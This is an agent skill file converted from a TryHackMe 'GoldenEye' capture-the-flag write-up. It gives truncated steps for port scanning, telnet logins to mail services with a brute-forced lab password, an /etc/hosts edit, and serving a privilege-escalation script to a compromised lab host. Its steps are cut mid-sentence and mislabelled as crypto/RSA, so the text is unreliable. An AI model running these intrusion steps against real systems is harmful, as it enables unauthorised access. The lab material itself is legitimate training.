---
id: challenge-goldeneye-0c9420
name: GoldenEye
description: Start Machine This room will be a guided challenge to hack the James Bond styled box and get root. Credit to creosote for creating this VM. This machine is used here with the explicit permission of the creator <3 So.. Lets get started! Answer the questions below First things first, connect to our network and deploy the machine. Question Done Use nmap to scan the network for all ports. How many ports are open? nmap -p- -Pn 4* Take a look on the website, take a dive into the source code too and remember to inspect all scripts! Question Done Who needs to make sure they update their default passwo
category: crypto
triggers: [goldeneye, rsa, unknown]
tools: [nmap, curl, wget, netcat, python, strings, file, exiftool, tcpdump, hydra, openssl, cyberchef, ltrace, strace, dig]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-82232e7247b7
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# GoldenEye

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-82232e7247b7.json` (`TECH-DB0742942ECF5A71`)
**Source validation:** `imported`

## When to use

- GoldenEye
- rsa
- Unknown

## Steps

### 1. Intro & Enumeration

Start Machine This room will be a guided challenge to hack the James Bond styled box and get root. Credit to creosote for creating this VM. This machine is used here with the explicit permission of the creator <3 So.. Lets get started! Answer the questions below First things first, connect to our network and deploy the machine. Question Done Use nmap to scan the network for all ports. How many ports are open? nmap -p- -Pn 4* Take a look on the website, take a dive into the source code too and re

**Expected:** ┌──(kali㉿kali)-[~/Downloads] └─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A -Pn .----. .-. .-. .----..---. .----. .---. .--. .-. .-. | {} }| { } |{ {__ {_ _}{ {__ / ___} / {} \ | `| | | .-. \| {_} |.-._} } | | .-._} }\ }/ /\ \| |\ | `-' `-'`-----'`----' `-' `----' `---' `-' `-'`-' `-' The Modern Day Port Scanner. ________________________________________ : https://discord.gg/GFrQsGy : : https://github.com/RustScan/RustScan : -------------------------------------- Nmap? More like slowmap

### 2. Its mail time...

Onto the next steps.. Answer the questions below Take a look at some of the other services you found using your nmap scan. Are the credentials you have re-usable? Question Done If those creds don't seem to work, can you use another program to find other users and passwords? Maybe Hydra?Whats their new password? pop3 secret1!* Inspect port 55007, what services is configured to use this port? telnet* Login using that service and the credentials you found earlier. Question Done What can you find on

**Expected:** ┌──(kali㉿kali)-[~/Downloads] └─$ telnet {target_ip} 25 Trying {target_ip}... Connected to {target_ip}. Escape character is '^]'. 220 ubuntu GoldentEye SMTP Electronic-Mail agent HELO telnet 250 ubuntu USER boris 502 5.5.2 Error: command not recognized QUIT 221 2.0.0 Bye Connection closed by foreign host. ┌──(kali㉿kali)-[~/Downloads] └─$ telnet {target_ip} 55007 Trying {target_ip}... Connected to {target_ip}. Escape character is '^]'. +OK GoldenEye POP3 Electronic-Mail System USER boris +OK PASS 

### 3. GoldenEye Operators Training

Enumeration really is key. Making notes and referring back to them can be lifesaving. We shall now go onto getting a user shell. Answer the questions below If you remembered in some of the emails you discovered, there is the severnaya-station.com website. To get this working, you need up update your DNS records to reveal it. If you're on Linux edit your "/etc/hosts" file and add: severnaya-station.com If you're on Windows do the same but in the "c:\Windows\System32\Drivers\etc\hosts" file Comple

**Expected:** └─$ tail /etc/hosts {target_ip} team.thm {target_ip} dev.team.thm {target_ip} set.windcorp.thm {target_ip} Osiris.windcorp.thm Osiris osiris.windcorp.thm {target_ip} UNATCO {target_ip} jack.thm #127.0.0.1 newcms.mofo.pwn {target_ip} holo.live {target_ip} www.holo.live admin.holo.live dev.holo.live {target_ip} severnaya-station.com view-source:http://severnaya-station.com/terminal.js var data = [ { GoldenEyeText: "Severnaya Auxiliary Control Station****TOP SECRET ACCESS****Accessing Server Identi

### 4. Privilege Escalation

Now that you have enumerated enough to get an administrative moodle login and gain a reverse shell, its time to priv esc. Answer the questions below Download the linuxprivchecker to enumerate installed development tools. To get the file onto the machine, you will need to wget your local machine as the VM will not be able to wget files on the internet. Follow the steps to get a file onto your VM: Download the linuxprivchecker file locally Navigate to the file on your file system Do: python -m Sim

**Expected:** ┌──(kali㉿kali)-[~/Downloads] └─$ nano linuxprivchecker.py ┌──(kali㉿kali)-[~/Downloads] └─$ python3 -m http.server 8000 Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ... {target_ip} - - [03/Feb/2023 14:29:44] "GET /linuxprivchecker.py HTTP/1.1" 200 ] 25,304 122KB/s in 0.2s 2023-02-03 11:29:45 (122 KB/s) - 'linuxprivchecker.py' saved [25304/25304] www-data@ubuntu:/tmp$ chmod +x linuxprivchecker.py www-data@ubuntu:/tmp$ pytho

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
